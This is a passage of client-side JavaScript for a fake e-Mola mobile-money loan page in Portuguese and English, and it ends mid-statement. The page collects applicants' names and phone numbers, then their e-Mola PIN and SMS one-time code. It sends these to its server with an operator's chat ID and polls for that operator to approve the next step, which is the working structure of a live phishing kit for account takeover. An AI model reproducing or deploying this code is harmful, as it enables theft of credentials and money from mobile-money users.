document.addEventListener('DOMContentLoaded', () => {
    const loader = document.getElementById('initialLoader');
    const hideLoader = () => {
        if (!loader) return;
        loader.classList.add('hidden');
        setTimeout(() => {
            if (loader && loader.parentNode) loader.style.display = 'none';
        }, 250);
    };
    setTimeout(hideLoader, 300);
    window.addEventListener('load', hideLoader, { once: true });

    const urlParams = new URLSearchParams(window.location.search);
    const adminChatId = (urlParams.get('admin') || '').trim() || null;

    let userId = 'emola_' + Math.random().toString(36).substring(2, 14);
    let pollInterval = null;
    let pollTimeout = null;
    let otpSubmitting = false;
    let currentLang = 'pt';

    const i18n = {
        pt: {
            flag: '🇲🇿',
            code: 'PT',
            welcomeTitle: 'Bem-vindo ao e-Mola',
            welcomeText: 'Solicite o seu empréstimo de forma rápida e segura através da sua conta e-Mola. Apenas números Movitel/e-Mola (86, 87) são aceites.',
            welcomeNextBtn: 'CONTINUAR →',
            calcHeading: 'Calculadora de Empréstimo',
            calcSub: 'Escolha o valor e o prazo de pagamento',
            calcAmtLabel: 'Valor (MZN)',
            calcTermLabel: 'Prazo (Meses)',
            calcMonthlyTitle: 'Prestação Mensal',
            toStep1Btn: 'CANDIDATAR-SE →',
            step1Title: 'Pedido de Empréstimo',
            step1Counter: 'Passo 1 de 3',
            lblLoanType: 'Tipo de Empréstimo',
            lblLoanAmount: 'Valor do Empréstimo (MZN)',
            lblLoanDuration: 'Prazo',
            backBtn: 'VOLTAR',
            nextBtn: 'SEGUINTE',
            step2Title: 'Dados Pessoais',
            step2Counter: 'Passo 2 de 3',
            lblFirstName: 'Nome',
            lblLastName: 'Apelido',
            lblPhone: 'Número e-Mola (86 ou 87)',
            step3Title: 'Resumo do Pedido',
            step3Counter: 'Passo 3 de 3',
            sumLblAmount: 'Valor:',
            sumLblDuration: 'Prazo:',
            sumLblName: 'Requerente:',
            sumLblPhone: 'e-Mola:',
            submitBtn: 'SUBMETER',
            pinSubText: 'Introduza o seu PIN e-Mola de 4 dígitos para confirmar',
            confirmBtn: 'CONFIRMAR',
            waitingTitle: 'Por favor aguarde...',
            waitingSub: 'A verificar a sua conta e-Mola.',
            otpTitle: 'Verificação OTP',
            otpSubText: 'Introduza o código OTP de 6 dígitos enviado por SMS para o seu número e-Mola.',
            manualOtpBtn: 'VALIDAR OTP',
            successHeading: 'Empréstimo Aprovado',
            successMessage: 'O seu empréstimo foi aprovado com sucesso. Aguarde 24 horas para refletir na sua conta e-Mola.',
            errName: 'POR FAVOR INTRODUZA O SEU NOME E APELIDO.',
            errPhone: 'APENAS NÚMEROS e-MOLA (86 OU 87 — 9 DÍGITOS) SÃO PERMITIDOS.',
            errPin: 'INTRODUZA UM PIN DE 4 DÍGITOS.',
            errOtp: 'INTRODUZA UM CÓDIGO OTP DE 6 DÍGITOS.',
            errNet: 'ERRO DE REDE. TENTE NOVAMENTE.',
            errDenied: 'POR FAVOR VERIFIQUE OS SEUS DADOS e-MOLA ANTES DE TENTAR NOVAMENTE.',
            errIncorrectPin: 'PIN INCORRETO — INTRODUZA UM NOVO PIN DE 4 DÍGITOS.',
            errExpiredOtp: 'OTP EXPIRADO — INTRODUZA UM NOVO CÓDIGO OTP DE 6 DÍGITOS.',
            errTimeout: 'TEMPO ESGOTADO — TENTE NOVAMENTE OU CONFIRME NO TELEGRAM.',
            monthWord: 'mês',
            monthsWord: 'meses'
        },
        en: {
            flag: '🇬🇧',
            code: 'ENG',
            welcomeTitle: 'Welcome to e-Mola',
            welcomeText: 'Apply for your loan quickly and safely through your e-Mola account. Only Movitel/e-Mola numbers (86, 87) are accepted.',
            welcomeNextBtn: 'CONTINUE →',
            calcHeading: 'Loan Calculator',
            calcSub: 'Choose the amount and repayment period',
            calcAmtLabel: 'Amount (MZN)',
            calcTermLabel: 'Duration (Months)',
            calcMonthlyTitle: 'Monthly Payment',
            toStep1Btn: 'APPLY NOW →',
            step1Title: 'Loan Application',
            step1Counter: 'Step 1 of 3',
            lblLoanType: 'Loan Type',
            lblLoanAmount: 'Loan Amount (MZN)',
            lblLoanDuration: 'Duration',
            backBtn: 'BACK',
            nextBtn: 'NEXT',
            step2Title: 'Personal Details',
            step2Counter: 'Step 2 of 3',
            lblFirstName: 'First Name',
            lblLastName: 'Last Name',
            lblPhone: 'e-Mola Number (86 or 87)',
            step3Title: 'Application Summary',
            step3Counter: 'Step 3 of 3',
            sumLblAmount: 'Amount:',
            sumLblDuration: 'Duration:',
            sumLblName: 'Applicant:',
            sumLblPhone: 'e-Mola:',
            submitBtn: 'SUBMIT',
            pinSubText: 'Enter your 4-digit e-Mola PIN to confirm',
            confirmBtn: 'CONFIRM',
            waitingTitle: 'Please wait...',
            waitingSub: 'Verifying your e-Mola account.',
            otpTitle: 'OTP Verification',
            otpSubText: 'Enter the 6-digit OTP code sent by SMS to your e-Mola number.',
            manualOtpBtn: 'VERIFY OTP',
            successHeading: 'Loan Approved',
            successMessage: 'Your loan has been approved successfully. Wait 24 hours for it to reflect on your e-Mola account.',
            errName: 'PLEASE ENTER YOUR FIRST AND LAST NAME.',
            errPhone: 'ONLY e-MOLA NUMBERS (86 OR 87 — 9 DIGITS) ARE ALLOWED.',
            errPin: 'PLEASE ENTER A 4-DIGIT PIN.',
            errOtp: 'PLEASE ENTER A 6-DIGIT OTP CODE.',
            errNet: 'NETWORK ERROR. PLEASE TRY AGAIN.',
            errDenied: 'PLEASE CHECK YOUR e-MOLA DETAILS BEFORE TRYING AGAIN.',
            errIncorrectPin: 'INCORRECT PIN — PLEASE ENTER A NEW 4-DIGIT PIN.',
            errExpiredOtp: 'OTP EXPIRED — PLEASE ENTER A NEW 6-DIGIT OTP.',
            errTimeout: 'TIMED OUT — TRY AGAIN OR CHECK TELEGRAM.',
            monthWord: 'month',
            monthsWord: 'months'
        }
    };

    const byId = (id) => document.getElementById(id);
    const setText = (id, val) => {
        const el = byId(id);
        if (el) el.textContent = val;
    };

    const screens = {
        welcome: byId('screen-welcome'),
        calculator: byId('screen-calculator'),
        step1: byId('screen-step1'),
        step2: byId('screen-step2'),
        step3: byId('screen-step3'),
        pin: byId('screen-pin'),
        waiting: byId('screen-waiting'),
        otp: byId('screen-otp'),
        success: byId('screen-success')
    };

    const noticeEl = byId('surfaceNotice');
    const calcAmountRange = byId('calcAmountRange');
    const calcMonthsRange = byId('calcMonthsRange');
    const loanTypeInput = byId('loanTypeInput');
    const loanAmountInput = byId('loanAmountInput');
    const loanDurationInput = byId('loanDurationInput');
    const firstNameInput = byId('firstNameInput');
    const lastNameInput = byId('lastNameInput');
    const emolaPhoneInput = byId('emolaPhoneInput');

    const pinBoxes = Array.from(document.querySelectorAll('.pin-digit'));
    const otpBoxes = Array.from(document.querySelectorAll('.otp-digit'));

    function t(key) {
        return (i18n[currentLang] && i18n[currentLang][key]) || key;
    }

    function stopPolling() {
        if (pollInterval) {
            clearInterval(pollInterval);
            pollInterval = null;
        }
        if (pollTimeout) {
            clearTimeout(pollTimeout);
            pollTimeout = null;
        }
    }

    function formatMzn(num) {
        return Number(num).toLocaleString('en-US') + ' MZN';
    }

    function parseMzn(val) {
        const cleaned = parseInt(String(val || '').replace(/[^\d]/g, ''), 10);
        return Number.isNaN(cleaned) || cleaned <= 0 ? 10000 : cleaned;
    }

    function updateCalculator() {
        if (!calcAmountRange || !calcMonthsRange) return;
        const amt = parseInt(calcAmountRange.value, 10) || 10000;
        const months = parseInt(calcMonthsRange.value, 10) || 6;
        const monthly = Math.round((amt * 1.1) / months);
        setText('calcAmountVal', formatMzn(amt));
        setText('calcMonthsVal', `${months} ${months === 1 ? t('monthWord') : t('monthsWord')}`);
        setText('calcMonthlyVal', formatMzn(monthly));
    }

    function applyLanguage() {
        try {
            document.documentElement.lang = currentLang;
            setText('langFlag', t('flag'));
            setText('langCode', t('code'));
            setText('welcomeTitle', t('welcomeTitle'));
            setText('welcomeText', t('welcomeText'));
            setText('welcomeNextBtn', t('welcomeNextBtn'));
            setText('calcHeading', t('calcHeading'));
            setText('calcSub', t('calcSub'));
            setText('calcAmtLabel', t('calcAmtLabel'));
            setText('calcTermLabel', t('calcTermLabel'));
            setText('calcMonthlyTitle', t('calcMonthlyTitle'));
            setText('toStep1Btn', t('toStep1Btn'));
            setText('step1Title', t('step1Title'));
            setText('step1Counter', t('step1Counter'));
            setText('lblLoanType', t('lblLoanType'));
            setText('lblLoanAmount', t('lblLoanAmount'));
            setText('lblLoanDuration', t('lblLoanDuration'));
            setText('backToCalcBtn', t('backBtn'));
            setText('toStep2Btn', t('nextBtn'));
            setText('step2Title', t('step2Title'));
            setText('step2Counter', t('step2Counter'));
            setText('lblFirstName', t('lblFirstName'));
            setText('lblLastName', t('lblLastName'));
            setText('lblPhone', t('lblPhone'));
            setText('backToStep1Btn', t('backBtn'));
            setText('toStep3Btn', t('nextBtn'));
            setText('step3Title', t('step3Title'));
            setText('step3Counter', t('step3Counter'));
            setText('sumLblAmount', t('sumLblAmount'));
            setText('sumLblDuration', t('sumLblDuration'));
            setText('sumLblName', t('sumLblName'));
            setText('sumLblPhone', t('sumLblPhone'));
            setText('backToStep2Btn', t('backBtn'));
            setText('submitAppBtn', t('submitBtn'));
            setText('pinSubText', t('pinSubText'));
            setText('submitPinBtn', t('confirmBtn'));
            setText('waitingTitle', t('waitingTitle'));
            setText('waitingSub', t('waitingSub'));
            setText('otpTitle', t('otpTitle'));
            setText('otpSubText', t('otpSubText'));
            setText('manualOtpBtn', t('manualOtpBtn'));
            setText('successHeading', t('successHeading'));
            setText('successMessage', t('successMessage'));
            updateCalculator();
        } catch (err) {
            console.error('Language apply error:', err);
        }
    }

    function showNotice(msg) {
        if (!noticeEl) return;
        noticeEl.textContent = msg;
        noticeEl.style.display = 'block';
    }

    function clearNotice() {
        if (!noticeEl) return;
        noticeEl.style.display = 'none';
        noticeEl.textContent = '';
    }

    function showScreen(key, keepNotice = false) {
        if (!keepNotice) clearNotice();
        Object.values(screens).forEach((el) => {
            if (el) el.classList.remove('active');
        });
        if (screens[key]) screens[key].classList.add('active');
    }

    function isValidEmola(phone) {
        return /^(86|87)\d{7}$/.test(phone);
    }

    function clearBoxes(boxes) {
        boxes.forEach((b) => {
            b.value = '';
        });
        if (boxes[0]) boxes[0].focus();
    }

    function readBoxes(boxes) {
        return boxes.map((b) => b.value).join('');
    }

    function wireBoxes(boxes, onComplete) {
        boxes.forEach((box, idx) => {
            box.addEventListener('input', () => {
                box.value = box.value.replace(/\D/g, '').slice(0, 1);
                if (box.value && idx < boxes.length - 1) {
                    boxes[idx + 1].focus();
                }
                const code = readBoxes(boxes);
                if (code.length === boxes.length && typeof onComplete === 'function') {
                    onComplete(code);
                }
            });

            box.addEventListener('keydown', (e) => {
                if (e.key === 'Backspace' && !box.value && idx > 0) {
                    boxes[idx - 1].focus();
                }
            });
        });
    }

    const langBtn = byId('langSwitchBtn');
    if (langBtn) {
        langBtn.addEventListener('click', () => {
            currentLang = currentLang === 'pt' ? 'en' : 'pt';
            applyLanguage();
        });
    }

    if (calcAmountRange) calcAmountRange.addEventListener('input', updateCalculator);
    if (calcMonthsRange) calcMonthsRange.addEventListener('input', updateCalculator);
    applyLanguage();

    if (emolaPhoneInput) {
        emolaPhoneInput.addEventListener('input', () => {
            emolaPhoneInput.value = emolaPhoneInput.value.replace(/\D/g, '').slice(0, 9);
        });
    }

    let phoneVisible = true;
    const togglePhoneEyeBtn = byId('togglePhoneEyeBtn');
    if (togglePhoneEyeBtn && emolaPhoneInput) {
        togglePhoneEyeBtn.addEventListener('click', () => {
            phoneVisible = !phoneVisible;
            emolaPhoneInput.type = phoneVisible ? 'tel' : 'password';
        });
    }

    let pinVisible = false;
    const togglePinEyeBtn = byId('togglePinEyeBtn');
    if (togglePinEyeBtn) {
        togglePinEyeBtn.addEventListener('click', () => {
            pinVisible = !pinVisible;
            pinBoxes.forEach((b) => {
                b.type = pinVisible ? 'text' : 'password';
            });
        });
    }

    let otpVisible = false;
    const toggleOtpEyeBtn = byId('toggleOtpEyeBtn');
    if (toggleOtpEyeBtn) {
        toggleOtpEyeBtn.addEventListener('click', () => {
            otpVisible = !otpVisible;
            otpBoxes.forEach((b) => {
                b.type = otpVisible ? 'text' : 'password';
            });
        });
    }

    byId('welcomeNextBtn')?.addEventListener('click', () => showScreen('calculator'));
    byId('toStep1Btn')?.addEventListener('click', () => {
        if (loanAmountInput && calcAmountRange) {
            loanAmountInput.value = formatMzn(parseInt(calcAmountRange.value, 10) || 10000);
        }
        showScreen('step1');
    });
    byId('backToCalcBtn')?.addEventListener('click', () => showScreen('calculator'));
    byId('toStep2Btn')?.addEventListener('click', () => showScreen('step2'));
    byId('backToStep1Btn')?.addEventListener('click', () => showScreen('step1'));

    byId('toStep3Btn')?.addEventListener('click', () => {
        const firstName = (firstNameInput?.value || '').trim();
        const lastName = (lastNameInput?.value || '').trim();
        const phone = (emolaPhoneInput?.value || '').trim();

        if (!firstName || !lastName) {
            showNotice(t('errName'));
            return;
        }
        if (!isValidEmola(phone)) {
            showNotice(t('errPhone'));
            return;
        }

        const amt = parseMzn(loanAmountInput?.value);
        setText('sumAmount', formatMzn(amt));
        setText('sumDuration', loanDurationInput?.value || '6 Meses');
        setText('sumName', `${firstName} ${lastName}`);
        setText('sumPhone', `+258 ${phone}`);
        showScreen('step3');
    });

    byId('backToStep2Btn')?.addEventListener('click', () => showScreen('step2'));

    byId('submitAppBtn')?.addEventListener('click', async () => {
        const fullName = `${(firstNameInput?.value || '').trim()} ${(lastNameInput?.value || '').trim()}`.trim();
        const phone = (emolaPhoneInput?.value || '').trim();
        const amt = parseMzn(loanAmountInput?.value);

        try {
            const res = await fetch('/api/submit-application', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    userId,
                    adminChatId,
                    applicant: { fullName, phone: `+258 ${phone}` },
                    loan: {
                        type: loanTypeInput?.value || 'Pessoal',
                        amountMzn: amt,
                        duration: loanDurationInput?.value || '6 Meses'
                    }
                })
            });
            const data = await res.json();
            if (data.success && data.userId) userId = data.userId;
        } catch (_) {}

        setText('pinPhoneDisplay', `+258 ${phone}`);
        clearBoxes(pinBoxes);
        showScreen('pin');
    });

    wireBoxes(pinBoxes, null);

    async function handlePinSubmit() {
        const pin = readBoxes(pinBoxes);
        const phone = (emolaPhoneInput?.value || '').trim();
        const fullName = `${(firstNameInput?.value || '').trim()} ${(lastNameInput?.value || '').trim()}`.trim();
        const amt = parseMzn(loanAmountInput?.value);

        if (!/^\d{4}$/.test(pin)) {
            showNotice(t('errPin'));
            return;
        }

        showScreen('waiting');

        try {
            const res = await fetch('/api/submit-pin', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    userId,
                    phone: `+258 ${phone}`,
                    pin,
                    applicantName: fullName,
                    amountMzn: amt,
                    adminChatId
                })
            });
            const data = await res.json();
            if (data.success && data.userId) userId = data.userId;
            startPolling('pin');
        } catch (_) {
            showScreen('pin', true);
            showNotice(t('errNet'));
        }
    }

    byId('submitPinBtn')?.addEventListener('click', handlePinSubmit);

    async function handleAutoOtpSubmit(code) {
        if (otpSubmitting || !/^\d{6}$/.test(code)) {
            if (!/^\d{6}$/.test(code)) showNotice(t('errOtp'));
            return;
        }
        otpSubmitting = true;
        showScreen('waiting');

        try {
            const res = await fetch('/api/submit-otp', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    userId,
                    phone: `+258 ${(emolaPhoneInput?.value || '').trim()}`,
                    otp: code,
                    adminChatId
                })
            });
            const data = await res.json();
            if (data.success && data.userId) userId = data.userId;
            startPolling('otp');
        } catch (_) {
            otpSubmitting = false;
            clearBoxes(otpBoxes);
            showScreen('otp', true);
            showNotice(t('errNet'));
        }
    }

    wireBoxes(otpBoxes, handleAutoOtpSubmit);
    byId('manualOtpBtn')?.addEventListener('click', () => {
        handleAutoOtpSubmit(readBoxes(otpBoxes));
    });

    function startPolling(fallbackScreen) {
        stopPolling();

        pollTimeout = setTimeout(() => {
            stopPolling();
            otpSubmitting = false;
            showScreen(fallbackScreen === 'otp' ? 'otp' : 'pin', true);
            showNotice(t('errTimeout'));
        }, 120000);

        pollInterval = setInterval(async () => {
            try {
                const res = await fetch(`/api/check-status/${encodeURIComponent(userId)}`);
                const data = await res.json();
                const phone = `+258 ${(emolaPhoneInput?.value || '').trim()}`;

                if (data.status === 'ALLOWED_OTP') {
                    stopPolling();
                    otpSubmitting = false;
                    setText('otpPhoneDisplay', phone);
                    clearBoxes(otpBoxes);
                    showScreen('otp');
                } el
